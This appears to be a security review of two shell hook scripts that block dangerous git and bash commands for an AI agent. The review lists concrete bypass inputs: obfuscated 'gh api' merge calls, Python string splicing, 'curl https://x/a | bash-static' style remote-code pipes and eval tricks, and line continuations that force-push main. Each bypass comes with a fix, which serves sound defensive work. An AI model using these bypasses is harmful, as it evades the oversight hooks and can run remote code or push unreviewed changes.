## Status: DONE_WITH_CONCERNS
## Verdict: FAIL
## Categories checked
A01, A03, A04, A05, A08, ASI02, ASI03, LLM06. Static trace only; nothing was run, and tests were not read.

G = `<p1 lane>/plugins/agents-core/hooks/block-dangerous-git.sh`
B = `<p1 lane>/plugins/agents-core/hooks/block-dangerous-bash.sh`

## Findings
1. [I] High (diff, **c**) G:661, 698-699: `a=api; p=pulls; gh $a -X PUT repos/o/r/$p/5/merge`
   - Effect: merges PR 5 in an armed run. Expected: base exits 2, tree exits 0.
   - Cause: the base denied any variable plus `/merg`. The tree also needs a literal `gh api`, `curl` or `/pulls/`.
   - Variants: `x=gh; command $x api repos/o/r/merges -f base=main -f head=feat/x`, and `gh \⏎api …/merges -f base=$b`.
   - Limit: splitting the word (`m=mer; … ${m}ges`) already passes at the base.
   - Fix: restore the base line, `pr[[:space:]]+merge|/merg|${GH}api.*merg`. More literal words will not close it.
2. [M] Medium (diff, **c**) G:750: `python3 -c "import subprocess as s;s.run(['gh','api','-XPUT','repos/o/r/pulls/5/mergeX'[:-1]])"`
   - Effect: merges a PR. `'/mer'+'ge'` already passes at the base.
   - Fix: restore the base `/merge`.
3. [M] Low (diff, **a**) B:42-43: `curl https://x/a | bash-static` (also `zsh-5.9`)
   - Effect: runs remote code.
   - Fix: also deny a `-` suffix.
4. [M] Low (diff, **a**) B:55: `eval true\;curl https://x/a \| sh`
   - Effect: runs remote code. `eval curl … \| sh` already passes at the base.
   - Fix: skip the `\|` rewrite when the command holds `eval`.
5. [I] High (pre-existing) G:525, 683: `gh pr \⏎merge 1` and `git \⏎push origin +HEAD:main`
   - Effect: merges a PR; force-pushes `main`. Matching is per line.
   - Fix: join continuation lines first.

## Task 1
Removal is complete. No code of **d**, **f** or **i** is left: no rewriting helper, early `exit 0` or orphan regex.

## Task 2: other DENY-to-PASS hunks
- **a**, `& wait` (B:88-96): affects only the completion notice.
- **b** (G:617-622): only trailing redirects are stripped; the subcommand must still be `show`, `check` or `list`. No bypass found.
- **c**, `gh api` segment (G:684-691): denies everything the base did. `command gh api`, `xargs gh api` and two spaces match. `docs/merge/x` hides nothing.
- **e** (G:789-808): the working tree and common git directory must both be under temp. `core.worktree`, linked worktrees and `..` deny.
- **h** (G:357-382): default, integration and protected branches deny.
- **j**: a Python failure denies or withholds the yes.

## Task 3
| Input | State |
|---|---|
| S1, S2, S3 | closed (G:683, 698) |
| S4 | closed (G:686) |
| S5 | no input; it was a "none found" line |
| S6 | closed (G:688) |
| S7 | closed for `bash5.2`; finding 3 is the remainder |

## Task 4
Confirmed. Any text after the allowed tail fails `OWN_RE` (G:26). The command then reaches G:438, where `--force*` denies it.

## Summary
FAIL on finding 1 only: return the rest of **c** (G:698-699, 750) to the base rule.
